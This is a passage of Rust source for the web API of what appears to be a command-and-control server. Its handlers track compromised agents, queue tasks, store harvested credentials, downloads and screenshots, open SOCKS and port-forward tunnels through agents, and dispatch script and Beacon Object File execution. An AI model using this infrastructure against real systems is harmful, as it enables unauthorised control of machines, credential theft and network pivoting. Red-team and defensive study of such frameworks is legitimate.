        ax_hook_id: String::new(), ax_handler_id: String::new(), wait_answer: false };
    let _ = user;
    dispatch_command(&st, "raw", &cmd).await
}

#[derive(Debug, Deserialize)]
pub struct AgentTagReq { #[serde(default, alias="agent_id_array")] pub ids: Vec<String>, pub tag: String }
pub async fn agent_set_tag(State(st): State<SharedState>, Json(b): Json<AgentTagReq>) -> Response {
    let mut s = st.write().await;
    let mut errors = Vec::new();
    for id in &b.ids {
        match s.agents.get_mut(id) {
            Some(a) => { a.extra["tags"] = json!(b.tag); }
            None => errors.push(format!("agent {} not found", id)),
        }
    }
    if errors.is_empty() { ok_msg("") } else { err200(&errors.join("\n")) }
}

#[derive(Debug, Deserialize)]
pub struct AgentMarkReq { #[serde(default, alias="agent_id_array")] pub ids: Vec<String>, pub mark: String }
pub async fn agent_set_mark(State(st): State<SharedState>, Json(b): Json<AgentMarkReq>) -> Response {
    let mut s = st.write().await;
    let mut errors = Vec::new();
    for id in &b.ids {
        match s.agents.get_mut(id) {
            Some(a) => { a.mark = b.mark.clone(); }
            None => errors.push(format!("agent {} not found", id)),
        }
    }
    if errors.is_empty() { ok_msg("") } else { err200(&errors.join("\n")) }
}

#[derive(Debug, Deserialize)]
pub struct AgentColorReq {
    #[serde(default, alias="agent_id_array")] pub ids: Vec<String>,
    #[serde(default)] pub bc: String,
    #[serde(default)] pub fc: String,
    #[serde(default)] pub reset: bool,
}
pub async fn agent_set_color(State(st): State<SharedState>, Json(b): Json<AgentColorReq>) -> Response {
    let color = if b.reset { String::new() } else { format!("{}-{}", b.bc, b.fc) };
    let mut s = st.write().await;
    let mut errors = Vec::new();
    for id in &b.ids {
        match s.agents.get_mut(id) {
            Some(a) => { a.extra["color"] = json!(color); }
            None => errors.push(format!("agent {} not found", id)),
        }
    }
    if errors.is_empty() { ok_msg("") } else { err200(&errors.join("\n")) }
}

/// POST /agent/update/data — partial agent field update (original AgentUpdateData).
#[derive(Debug, Deserialize)]
pub struct AgentUpdateReq {
    pub agent_id: String,
    #[serde(default)] pub internal_ip: Option<String>,
    #[serde(default)] pub external_ip: Option<String>,
    #[serde(default)] pub gmt_offset: Option<i64>,
    #[serde(default)] pub acp: Option<i64>,
    #[serde(default)] pub oemcp: Option<i64>,
    #[serde(default)] pub pid: Option<String>,
    #[serde(default)] pub tid: Option<String>,
    #[serde(default)] pub arch: Option<String>,
    #[serde(default)] pub elevated: Option<bool>,
    #[serde(default)] pub process: Option<String>,
    #[serde(default)] pub os: Option<i64>,
    #[serde(default)] pub os_desc: Option<String>,
    #[serde(default)] pub domain: Option<String>,
    #[serde(default)] pub computer: Option<String>,
    #[serde(default)] pub username: Option<String>,
    #[serde(default)] pub impersonated: Option<String>,
    #[serde(default)] pub tags: Option<String>,
    #[serde(default)] pub mark: Option<String>,
    #[serde(default)] pub color: Option<String>,
}
pub async fn agent_update_data(State(st): State<SharedState>, Json(b): Json<AgentUpdateReq>) -> Response {
    if b.agent_id.is_empty() { return err200("agent_id is required"); }
    let mut s = st.write().await;
    let a = match s.agents.get_mut(&b.agent_id) {
        Some(a) => a,
        None => return err200("agent not found"),
    };
    if let Some(v) = b.internal_ip { a.extra["internal_ip"] = json!(v); }
    if let Some(v) = b.external_ip { a.ip = v; }
    if let Some(v) = b.gmt_offset { a.extra["gmt_offset"] = json!(v); }
    if let Some(v) = b.acp { a.extra["acp"] = json!(v); }
    if let Some(v) = b.oemcp { a.extra["oemcp"] = json!(v); }
    if let Some(v) = b.pid { a.extra["pid"] = json!(v); }
    if let Some(v) = b.tid { a.extra["tid"] = json!(v); }
    if let Some(v) = b.arch { a.arch = v; }
    if let Some(v) = b.elevated { a.extra["elevated"] = json!(v); }
    if let Some(v) = b.process { a.extra["process"] = json!(v); }
    if let Some(v) = b.os { a.extra["os"] = json!(v); }
    if let Some(v) = b.os_desc { a.os = v; }
    if let Some(v) = b.domain { a.extra["domain"] = json!(v); }
    if let Some(v) = b.computer { a.computer = v; }
    if let Some(v) = b.username { a.username = v; }
    if let Some(v) = b.impersonated { a.extra["impersonated"] = json!(v); }
    if let Some(v) = b.tags { a.extra["tags"] = json!(v); }
    if let Some(v) = b.mark { a.mark = v; }
    if let Some(v) = b.color { a.extra["color"] = json!(v); }
    a.last_seen = Utc::now();
    ok_msg("")
}

// ===================== TASKS =====================
// Original: cancel/delete take {"agent_id","tasks_array":[...]}
// task/list requires ?agent_id= with optional limit/offset.

#[derive(Debug, Deserialize)]
pub struct TaskIdsReq { pub agent_id: String, #[serde(default)] pub tasks_array: Vec<String> }

async fn task_ids_op(st: &SharedState, b: &TaskIdsReq, op: &str) -> Response {
    if b.agent_id.is_empty() { return err200("agent_id is required"); }
    let mut s = st.write().await;
    let mut errors = Vec::new();
    for tid in &b.tasks_array {
        match s.tasks.get_mut(tid) {
            Some(t) if t.agent_id == b.agent_id => {
                if op == "cancel" { t.status = "cancelled".into(); }
                else { s.tasks.remove(tid); }
            }
            _ => errors.push(format!("task {} not found", tid)),
        }
    }
    if errors.is_empty() { ok_msg("") } else { err200(&errors.join("\n")) }
}
pub async fn task_cancel(State(st): State<SharedState>, Json(b): Json<TaskIdsReq>) -> Response { task_ids_op(&st, &b, "cancel").await }
pub async fn task_delete(State(st): State<SharedState>, Json(b): Json<TaskIdsReq>) -> Response { task_ids_op(&st, &b, "delete").await }

/// GET /agent/task/list?agent_id=&limit=&offset= — completed tasks only.
pub async fn task_list(State(st): State<SharedState>, Query(q): Query<HashMap<String,String>>) -> Response {
    let agent = q.get("agent_id").map(|s| s.as_str()).unwrap_or("");
    if agent.is_empty() { return err200("agent_id is required"); }
    let limit: usize = q.get("limit").and_then(|v| v.parse().ok()).unwrap_or(200);
    let offset: usize = q.get("offset").and_then(|v| v.parse().ok()).unwrap_or(0);
    let s = st.read().await;
    let mut list: Vec<&Task> = s.tasks.values()
        .filter(|t| t.agent_id == agent && t.status != "tasked")
        .collect();
    list.sort_by(|a, b| a.created.cmp(&b.created));
    let page: Vec<&Task> = list.into_iter().skip(offset).take(limit).collect();
    ok(json!(page))
}

/// POST /agent/task/hook — original AgentTaskHook {a_id,a_task_id,a_hook_id,a_job_index,a_msg_type,a_message,a_text,a_completed}
#[derive(Debug, Deserialize)]
pub struct TaskHookReq {
    pub a_id: String,
    pub a_task_id: String,
    #[serde(default)] pub a_hook_id: String,
    #[serde(default)] pub a_job_index: i64,
    #[serde(default)] pub a_msg_type: i64,
    #[serde(default)] pub a_message: String,
    #[serde(default)] pub a_text: String,
    #[serde(default)] pub a_completed: bool,
}
pub async fn task_hook(State(st): State<SharedState>, headers: HeaderMap, Json(b): Json<TaskHookReq>) -> Response {
    let user = username_from_headers(&st, &headers).await.unwrap_or_else(|| "unknown".into());
    let mut s = st.write().await;
    if let Some(t) = s.tasks.get_mut(&b.a_task_id) {
        t.result = if b.a_text.is_empty() { b.a_message.clone() } else { b.a_text.clone() };
        t.status = if b.a_completed { "completed".into() } else { "running".into() };
        t.extra["hook_id"] = json!(b.a_hook_id);
        t.extra["job_index"] = json!(b.a_job_index);
        t.extra["msg_type"] = json!(b.a_msg_type);
        t.extra["client"] = json!(user);
    }
    let _ = s.events.send(json!({"type":"task","action":"hook","id":b.a_task_id,"agent_id":b.a_id}).to_string());
    ok_msg("")
}

/// POST /agent/task/save — original TaskSave {agent_id,command_line,message_type,message,clear_text}
#[derive(Debug, Deserialize)]
pub struct TaskSaveReq {
    pub agent_id: String,
    #[serde(default)] pub command_line: String,
    #[serde(default)] pub message_type: i64,
    #[serde(default)] pub message: String,
    #[serde(default)] pub clear_text: String,
}
pub async fn task_save(State(st): State<SharedState>, headers: HeaderMap, Json(b): Json<TaskSaveReq>) -> Response {
    let user = username_from_headers(&st, &headers).await.unwrap_or_else(|| "unknown".into());
    let id = Uuid::new_v4().to_string();
    let task = Task {
        id: id.clone(), agent_id: b.agent_id.clone(), command: b.command_line.clone(),
        status: "completed".into(),
        result: if b.clear_text.is_empty() { b.message.clone() } else { b.clear_text.clone() },
        created: Utc::now(),
        extra: json!({"kind":"save","client":user,"msg_type":b.message_type}),
    };
    st.write().await.tasks.insert(id, task);
    ok_msg("")
}

// ===================== CHAT =====================

#[derive(Debug, Deserialize)]
pub struct ChatReq { pub message: String }
pub async fn chat_send(State(st): State<SharedState>, headers: HeaderMap, Json(b): Json<ChatReq>) -> Response {
    let user = username_from_headers(&st, &headers).await.unwrap_or_else(|| "unknown".into());
    let m = ChatMsg { from: user.clone(), message: b.message.clone(), time: Utc::now() };
    let mut s = st.write().await;
    let _ = s.events.send(json!({"type":"chat","from":user,"message":b.message}).to_string());
    s.chat.push(m);
    ok(json!({"ok": true, "message": ""}))
}

// ===================== DOWNLOADS =====================
// Original: sync takes {"file_id"} → {"ok","filename","content":base64}
// delete takes {"file_id_array":[...]}

pub async fn download_list(State(st): State<SharedState>) -> Response {
    let s = st.read().await;
    let list: Vec<&Download> = s.downloads.values().collect();
    ok(json!(list))
}

#[derive(Debug, Deserialize)]
pub struct FileIdReq { pub file_id: String }
pub async fn download_sync(State(st): State<SharedState>, Json(b): Json<FileIdReq>) -> Response {
    let s = st.read().await;
    match s.files.get(&b.file_id) {
        Some(bytes) => {
            let fname = s.file_names.get(&b.file_id).cloned().unwrap_or_else(|| b.file_id.clone());
            // original strips "<id>_" prefix from stored filename
            let display = fname.splitn(2, '_').nth(1).unwrap_or(&fname).to_string();
            ok(json!({"ok": true, "filename": display, "content": B64.encode(bytes)}))
        }
        None => err200("file not found"),
    }
}

#[derive(Debug, Deserialize)]
pub struct FileIdsReq { #[serde(default)] pub file_id_array: Vec<String> }
pub async fn download_delete(State(st): State<SharedState>, Json(b): Json<FileIdsReq>) -> Response {
    let mut s = st.write().await;
    let mut errors = Vec::new();
    for id in &b.file_id_array {
        if s.downloads.remove(id).is_none() { errors.push(format!("{} not found", id)); }
        s.files.remove(id);
        s.file_names.remove(id);
    }
    if errors.is_empty() { ok_msg("") } else { err200(&errors.join("\n")) }
}

// ===================== SCREENSHOTS =====================
// Original: image?screen_id= → image/png bytes; remove/setnote take arrays.

pub async fn screen_list(State(st): State<SharedState>) -> Response {
    let s = st.read().await;
    let list: Vec<&Screenshot> = s.screenshots.values().collect();
    ok(json!(list))
}

pub async fn screen_image(State(st): State<SharedState>, Query(q): Query<HashMap<String,String>>) -> Response {
    let id = q.get("screen_id").map(|s| s.as_str()).unwrap_or("");
    let s = st.read().await;
    match s.screenshots.get(id) {
        Some(x) => match B64.decode(&x.data_b64) {
            Ok(bytes) => Response::builder()
                .status(StatusCode::OK)
                .header(header::CONTENT_TYPE, "image/png")
                .body(Body::from(bytes))
                .unwrap_or_else(|_| err(StatusCode::INTERNAL_SERVER_ERROR, "build response")),
            Err(_) => err200("corrupt image data"),
        },
        None => err200("screen not found"),
    }
}

#[derive(Debug, Deserialize)]
pub struct ScreenIdsReq { #[serde(default, alias="screen_id_array")] pub ids: Vec<String>, #[serde(default)] pub note: String }

async fn screen_op(st: &SharedState, b: &ScreenIdsReq, op: &str) -> Response {
    let mut s = st.write().await;
    let mut errors = Vec::new();
    for id in &b.ids {
        match s.screenshots.get_mut(id) {
            Some(x) => {
                if op == "note" { x.note = b.note.clone(); }
                else { s.screenshots.remove(id); }
            }
            None => errors.push(format!("{} not found", id)),
        }
    }
    if errors.is_empty() { ok_msg("") } else { err200(&errors.join("\n")) }
}
pub async fn screen_setnote(State(st): State<SharedState>, Json(b): Json<ScreenIdsReq>) -> Response { screen_op(&st, &b, "note").await }
pub async fn screen_remove(State(st): State<SharedState>, Json(b): Json<ScreenIdsReq>) -> Response { screen_op(&st, &b, "remove").await }

// ===================== CREDENTIALS =====================
// Original: add {"creds":[...]}, edit {cred_id,...}, remove {"cred_id_array"},
// set/tag {"id_array":[...],"tag"}

pub async fn creds_list(State(st): State<SharedState>) -> Response {
    let s = st.read().await;
    let list: Vec<&Credential> = s.creds.values().collect();
    ok(json!(list))
}

#[derive(Debug, Deserialize)]
pub struct CredsAddReq { #[serde(default)] pub creds: Vec<Value> }
pub async fn creds_add(State(st): State<SharedState>, Json(b): Json<CredsAddReq>) -> Response {
    let mut s = st.write().await;
    for v in &b.creds {
        let c = cred_from(v);
        s.creds.insert(c.id.clone(), c);
    }
    let _ = s.events.send(json!({"type":"creds","action":"add"}).to_string());
    ok_msg("")
}

fn cred_from(v: &Value) -> Credential {
    Credential {
        id: v.get("id").and_then(|x|x.as_str()).unwrap_or(&Uuid::new_v4().to_string()).to_string(),
        username: v.get("username").and_then(|x|x.as_str()).unwrap_or("").into(),
        password: v.get("password").and_then(|x|x.as_str()).unwrap_or("").into(),
        realm: v.get("realm").and_then(|x|x.as_str()).unwrap_or("").into(),
        cred_type: v.get("type").or_else(||v.get("cred_type")).and_then(|x|x.as_str()).unwrap_or("plaintext").into(),
        tag: v.get("tag").and_then(|x|x.as_str()).unwrap_or("").into(),
        storage: v.get("storage").and_then(|x|x.as_str()).unwrap_or("").into(),
        host: v.get("host").and_then(|x|x.as_str()).unwrap_or("").into(),
    }
}

#[derive(Debug, Deserialize)]
pub struct CredEditReq {
    pub cred_id: String,
    #[serde(default)] pub username: String,
    #[serde(default)] pub password: String,
    #[serde(default)] pub realm: String,
    #[serde(default)] pub r#type: String,
    #[serde(default)] pub tag: String,
    #[serde(default)] pub storage: String,
    #[serde(default)] pub host: String,
}
pub async fn creds_edit(State(st): State<SharedState>, Json(b): Json<CredEditReq>) -> Response {
    let mut s = st.write().await;
    match s.creds.get_mut(&b.cred_id) {
        Some(c) => {
            c.username = b.username; c.password = b.password; c.realm = b.realm;
            if !b.r#type.is_empty() { c.cred_type = b.r#type; }
            c.tag = b.tag; c.storage = b.storage; c.host = b.host;
            ok_msg("")
        }
        None => err200("credential not found"),
    }
}

#[derive(Debug, Deserialize)]
pub struct CredIdsReq { #[serde(default)] pub cred_id_array: Vec<String> }
pub async fn creds_remove(State(st): State<SharedState>, Json(b): Json<CredIdsReq>) -> Response {
    let mut s = st.write().await;
    let mut errors = Vec::new();
    for id in &b.cred_id_array {
        if s.creds.remove(id).is_none() { errors.push(format!("{} not found", id)); }
    }
    if errors.is_empty() { ok_msg("") } else { err200(&errors.join("\n")) }
}

#[derive(Debug, Deserialize)]
pub struct CredTagReq { #[serde(default, alias="id_array")] pub ids: Vec<String>, #[serde(default)] pub tag: String }
pub async fn creds_set_tag(State(st): State<SharedState>, Json(b): Json<CredTagReq>) -> Response {
    let mut s = st.write().await;
    for id in &b.ids { if let Some(c) = s.creds.get_mut(id) { c.tag = b.tag.clone(); } }
    ok_msg("")
}

// ===================== TARGETS =====================
// Original: add {"targets":[...]}, edit {t_target_id,t_computer,...},
// remove {"target_id_array"}, set/tag {"id_array","tag"}

pub async fn targets_list(State(st): State<SharedState>) -> Response {
    let s = st.read().await;
    let list: Vec<&Target> = s.targets.values().collect();
    ok(json!(list))
}

#[derive(Debug, Deserialize)]
pub struct TargetsAddReq { #[serde(default)] pub targets: Vec<Value> }
pub async fn targets_add(State(st): State<SharedState>, Json(b): Json<TargetsAddReq>) -> Response {
    let mut s = st.write().await;
    for v in &b.targets {
        let t = target_from(v);
        s.targets.insert(t.id.clone(), t);
    }
    let _ = s.events.send(json!({"type":"targets","action":"add"}).to_string());
    ok_msg("")
}

fn target_from(v: &Value) -> Target {
    Target {
        id: v.get("id").and_then(|x|x.as_str()).unwrap_or(&Uuid::new_v4().to_string()).to_string(),
        host: v.get("host").or_else(|| v.get("address")).and_then(|x|x.as_str()).unwrap_or("").into(),
        port: v.get("port").and_then(|x|x.as_u64()).unwrap_or(0) as u16,
        computer: v.get("computer").and_then(|x|x.as_str()).unwrap_or("").into(),
        domain: v.get("domain").and_then(|x|x.as_str()).unwrap_or("").into(),
        os: v.get("os").and_then(|x|x.as_i64()).unwrap_or(0),
        os_desk: v.get("os_desk").and_then(|x|x.as_str()).unwrap_or("").into(),
        tag: v.get("tag").or_else(|| v.get("t_tag")).and_then(|x|x.as_str()).unwrap_or("").into(),
        info: v.get("info").and_then(|x|x.as_str()).unwrap_or("").into(),
        alive: v.get("alive").and_then(|x|x.as_bool()).unwrap_or(true),
        description: v.get("description").and_then(|x|x.as_str()).unwrap_or("").into(),
    }
}

#[derive(Debug, Deserialize)]
pub struct TargetEditReq {
    pub t_target_id: String,
    #[serde(default)] pub t_computer: String,
    #[serde(default)] pub t_domain: String,
    #[serde(default)] pub t_address: String,
    #[serde(default)] pub t_os: i64,
    #[serde(default)] pub t_os_desk: String,
    #[serde(default)] pub t_tag: String,
    #[serde(default)] pub t_info: String,
    #[serde(default)] pub t_alive: bool,
}
pub async fn targets_edit(State(st): State<SharedState>, Json(b): Json<TargetEditReq>) -> Response {
    let mut s = st.write().await;
    match s.targets.get_mut(&b.t_target_id) {
        Some(t) => {
            t.computer = b.t_computer; t.domain = b.t_domain; t.host = b.t_address;
            t.os = b.t_os; t.os_desk = b.t_os_desk; t.tag = b.t_tag;
            t.info = b.t_info; t.alive = b.t_alive;
            ok_msg("")
        }
        None => err200("target not found"),
    }
}

#[derive(Debug, Deserialize)]
pub struct TargetIdsReq { #[serde(default)] pub target_id_array: Vec<String> }
pub async fn targets_remove(State(st): State<SharedState>, Json(b): Json<TargetIdsReq>) -> Response {
    let mut s = st.write().await;
    let mut errors = Vec::new();
    for id in &b.target_id_array {
        if s.targets.remove(id).is_none() { errors.push(format!("{} not found", id)); }
    }
    if errors.is_empty() { ok_msg("") } else { err200(&errors.join("\n")) }
}

#[derive(Debug, Deserialize)]
pub struct TargetTagReq { #[serde(default, alias="id_array")] pub ids: Vec<String>, #[serde(default)] pub tag: String }
pub async fn targets_set_tag(State(st): State<SharedState>, Json(b): Json<TargetTagReq>) -> Response {
    let mut s = st.write().await;
    for id in &b.ids { if let Some(t) = s.targets.get_mut(id) { t.tag = b.tag.clone(); } }
    ok_msg("")
}

// ===================== TUNNELS =====================
// Original bodies: socks5 {agent_id,listen,desc,l_host,l_port,use_auth,username,password}
// socks4 {agent_id,listen,desc,l_host,l_port}
// lportfwd {agent_id,listen,desc,l_host,l_port,t_host,t_port}
// rportfwd {agent_id,listen,desc,port,t_host,t_port}
// stop {"p_tunnel_id"}, set/info {"p_tunnel_id","p_info"}

pub async fn tunnel_list(State(st): State<SharedState>) -> Response {
    let s = st.read().await;
    let list: Vec<&Tunnel> = s.tunnels.values().collect();
    ok(json!(list))
}

#[derive(Debug, Deserialize)]
pub struct TunnelStartReq {
    pub agent_id: String,
    #[serde(default)] pub listen: bool,
    #[serde(default)] pub desc: String,
    #[serde(default)] pub l_host: String,
    #[serde(default)] pub l_port: i64,
    #[serde(default)] pub port: i64,
    #[serde(default)] pub t_host: String,
    #[serde(default)] pub t_port: i64,
    #[serde(default)] pub use_auth: bool,
    #[serde(default)] pub username: String,
    #[serde(default)] pub password: String,
}

async fn tunnel_start(st: &SharedState, b: &TunnelStartReq, kind: &str, user: &str) -> Response {
    if b.agent_id.is_empty() { return err200("agent_id is required"); }
    let host = if kind == "rportfwd" { String::new() } else { b.l_host.clone() };
    if kind != "rportfwd" && host.is_empty() { return err200("l_host is required"); }
    let p = if kind == "rportfwd" { b.port } else { b.l_port };
    if p < 1 || p > 65535 { return err200("port must be from 1 to 65535"); }
    if kind == "lportfwd" || kind == "rportfwd" {
        if b.t_host.is_empty() { return err200("t_host is required"); }
        if b.t_port < 1 || b.t_port > 65535 { return err200("t_port must be from 1 to 65535"); }
    }
    if kind == "socks5" && b.use_auth {
        if b.username.is_empty() { return err200("username is required"); }
        if b.password.is_empty() { return err200("password is required"); }
    }
    let agent_exists = st.read().await.agents.contains_key(&b.agent_id);
    if !agent_exists { return err200("agent not found"); }
    let id = Uuid::new_v4().to_string();
    let t = Tunnel {
        id: id.clone(), tunnel_type: kind.into(), agent_id: b.agent_id.clone(),
        client: user.into(), host, port: p as u16, status: "active".into(),
        info: b.desc.clone(),
        extra: json!({"listen":b.listen,"t_host":b.t_host,"t_port":b.t_port,"use_auth":b.use_auth}),
    };
    {
        let mut s = st.write().await;
        s.tunnels.insert(id.clone(), t);
        let _ = s.events.send(json!({"type":"tunnel","action":"start","id":id}).to_string());
    }
    match crate::tunnels::start_tunnel(st.clone(), &id).await {
        Ok(port) => ok(json!({"message": id, "ok": true, "port": port})),
        Err(e) => {
            st.write().await.tunnels.remove(&id);
            err200(&format!("Tunnel error: {}", e))
        }
    }
}

pub async fn tunnel_socks5(State(st): State<SharedState>, headers: HeaderMap, Json(b): Json<TunnelStartReq>) -> Response {
    let u = username_from_headers(&st, &headers).await.unwrap_or_default();
    tunnel_start(&st, &b, "socks5", &u).await
}
pub async fn tunnel_socks4(State(st): State<SharedState>, headers: HeaderMap, Json(b): Json<TunnelStartReq>) -> Response {
    let u = username_from_headers(&st, &headers).await.unwrap_or_default();
    tunnel_start(&st, &b, "socks4", &u).await
}
pub async fn tunnel_lportfwd(State(st): State<SharedState>, headers: HeaderMap, Json(b): Json<TunnelStartReq>) -> Response {
    let u = username_from_headers(&st, &headers).await.unwrap_or_default();
    tunnel_start(&st, &b, "lportfwd", &u).await
}
pub async fn tunnel_rportfwd(State(st): State<SharedState>, headers: HeaderMap, Json(b): Json<TunnelStartReq>) -> Response {
    let u = username_from_headers(&st, &headers).await.unwrap_or_default();
    tunnel_start(&st, &b, "rportfwd", &u).await
}

#[derive(Debug, Deserialize)]
pub struct TunnelIdReq { pub p_tunnel_id: String }
pub async fn tunnel_stop(State(st): State<SharedState>, Json(b): Json<TunnelIdReq>) -> Response {
    let found = {
        let mut s = st.write().await;
        match s.tunnels.get_mut(&b.p_tunnel_id) {
            Some(t) => { t.status = "stopped".into(); true }
            None => false,
        }
    };
    if !found { return err200("tunnel not found"); }
    crate::tunnels::stop_tunnel(&st, &b.p_tunnel_id).await;
    ok_msg("Tunnel stopped")
}

#[derive(Debug, Deserialize)]
pub struct TunnelInfoReq { pub p_tunnel_id: String, #[serde(default)] pub p_info: String }
pub async fn tunnel_set_info(State(st): State<SharedState>, Json(b): Json<TunnelInfoReq>) -> Response {
    let mut s = st.write().await;
    match s.tunnels.get_mut(&b.p_tunnel_id) {
        Some(t) => { t.info = b.p_info; ok_msg("Tunnel info updated") }
        None => err200("tunnel not found"),
    }
}

// ===================== SERVICES =====================
// Original: list → {"message":"success","services":[...]}
// call {"service","command","args"} → {"message":"success","result":"ok"}

pub async fn service_list(State(st): State<SharedState>) -> Response {
    let _ = st;
    ok(json!({"message":"success","services":[
        {"name":"axscript","description":"AxScript engine: run .ps1/.py/.js/.vbs scripts through an agent"},
        {"name":"bof","description":"Beacon Object File execution: in-process COFF loader in the agent"}
    ]}))
}

#[derive(Debug, Deserialize)]
pub struct ServiceCallReq { pub service: String, #[serde(default)] pub command: String, #[serde(default)] pub args: String }
pub async fn service_call(State(st): State<SharedState>, headers: HeaderMap, Json(b): Json<ServiceCallReq>) -> Response {
    let user = username_from_headers(&st, &headers).await.unwrap_or_else(|| "unknown".into());
    if b.service.is_empty() { return ok(json!({"message":"error","error":"service_name is required"})); }
    match b.service.as_str() {
        "axscript" | "bof" => {
            // args: {"agent_id": "...", "file_id": "...", "name": "x.ps1", "arguments": "..."}
            let v: Value = serde_json::from_str(&b.args).unwrap_or(json!({}));
            let agent_id = v.get("agent_id").and_then(|x| x.as_str()).unwrap_or("").to_string();
            let file_id = v.get("file_id").and_then(|x| x.as_str()).unwrap_or("").to_string();
            let name = v.get("name").and_then(|x| x.as_str()).unwrap_or("script.ps1").to_string();
            let extra = v.get("arguments").and_then(|x| x.as_str()).unwrap_or("").to_string();
            if agent_id.is_empty() || file_id.is_empty() {
                return ok(json!({"message":"error","error":"args must be JSON with agent_id and file_id"}));
            }
            let cmdline = if b.service == "bof" {
                format!("bof {} {}", file_id, extra).trim().to_string()
            } else {
                format!("axscript {} {} {}", file_id, name, extra).trim().to_string()
            };
            let task_id = Uuid::new_v4().to_string();
            let task = Task {
                id: task_id.clone(), agent_id: agent_id.clone(),
                command: cmdline,
                status: "tasked".into(), result: String::new(), created: Utc::now(),
                extra: json!({"kind":"service","client":user,"service":b.service,"file_id":file_id}),
            };
            let mut s = st.write().await;
            if !s.agents.contains_key(&agent_id) { return ok(json!({"message":"error","error":"agent not found"})); }
            s.tasks.insert(task_id.clone(), task);
            let _ = s.events.send(json!({"type":"task","action":"create","id":task_id,"agent_id":agent_id}).to_string());
            ok(json!({"message":"success","result":task_id}))
        }
        _ => ok(json!({"message":"error","error":"unknown service"})),
    }
}

// ===================== WebSocket (legacy JWT variant kept for compat) =====================
// The original only exposes /connect via OTP. We keep this handler registered
// under /connect_jwt so old clients still work, but /connect is OTP-based.

pub async fn ws_handler(State(st): State<SharedState>, ws: WebSocketUpgrade) -> Response {
    ws.on_upgrade(move |socket| async move {
        let mut events = st.read().await.events.subscribe();
        let (mut tx, mut rx) = socket.split();
        use futures::{SinkExt, StreamExt};
        loop {
            tokio::select! {
                Ok(msg) = events.recv() => { let _ = tx.send(axum::extract::ws::Message::Text(msg)).await; }
                Some(msg) = rx.next() => { if matches!(msg, Ok(axum::extract::ws::Message::Close(_))) { break; } }
            }
        }
    })
}
